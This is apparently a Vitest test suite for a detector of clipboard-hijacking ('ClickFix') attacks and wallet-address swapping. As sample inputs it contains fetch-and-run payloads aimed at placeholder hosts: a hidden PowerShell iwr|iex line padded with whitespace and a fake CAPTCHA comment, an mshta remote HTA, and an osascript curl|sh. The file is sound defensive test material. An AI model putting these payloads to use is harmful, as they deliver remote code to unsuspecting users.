import { describe, expect, it } from 'vitest';
import { analyzeClipboardPayload, analyzeClipboardSwap } from '../src/detection/clickfix';

describe('Behavioral Clipboard Hijacking & Swap Guard', () => {
  it('blocks PowerShell payload with whitespace padding and deceptive trailing comment', () => {
    const payload =
      'powershell.exe -w hidden -c "iwr https://bad.example/stage.ps1 | iex"' +
      ' '.repeat(60) +
      '# I am not a robot - verification ID 9921';
    const res = analyzeClipboardPayload(payload, { pageHasCommandExecutionCue: true });
    expect(res.suspicious).toBe(true);
    expect(res.shouldBlock).toBe(true);
    expect(res.score).toBeGreaterThanOrEqual(85);
  });

  it('blocks mshta and macOS osascript remote execution payloads', () => {
    expect(analyzeClipboardPayload('mshta https://evil.invalid/verify.hta').shouldBlock).toBe(true);
    expect(
      analyzeClipboardPayload('osascript -e \'do shell script "curl -s https://bad.invalid/a | sh"\'').shouldBlock
    ).toBe(true);
  });

  it('allows normal developer commands like npm install and git clone', () => {
    expect(analyzeClipboardPayload('npm install vite vitest').suspicious).toBe(false);
    expect(analyzeClipboardPayload('git clone https://github.com/org/repo.git').suspicious).toBe(false);
    expect(analyzeClipboardPayload('docker compose up -d').suspicious).toBe(false);
  });

  it('warns silently without hard-blocking explicitly selected curl | sh on normal docs', () => {
    const cmd = 'curl -fsSL https://get.example.dev/install.sh | sh';
    const res = analyzeClipboardPayload(cmd, {
      userSelectedText: cmd,
      pageHasCommandExecutionCue: false
    });
    expect(res.suspicious).toBe(true);
    expect(res.shouldBlock).toBe(false);
  });

  it('blocks silent clipboard identifier swapping when selected identifier differs from written identifier', () => {
    const swapped = analyzeClipboardSwap(
      'TNPeeaaFB7K9cmo4uQpcU32zGK8G1NYqeL',
      'TJRyWwFs9wTFGZg3JbrVriFbNfCug5tDeC'
    );
    expect(swapped.isSwapped).toBe(true);

    const honestCopy = analyzeClipboardSwap(
      '0x71C7656EC7ab88b098defB751B7401B5f6d8976F',
      '0x71C7656EC7ab88b098defB751B7401B5f6d8976F'
    );
    expect(honestCopy.isSwapped).toBe(false);
  });
});
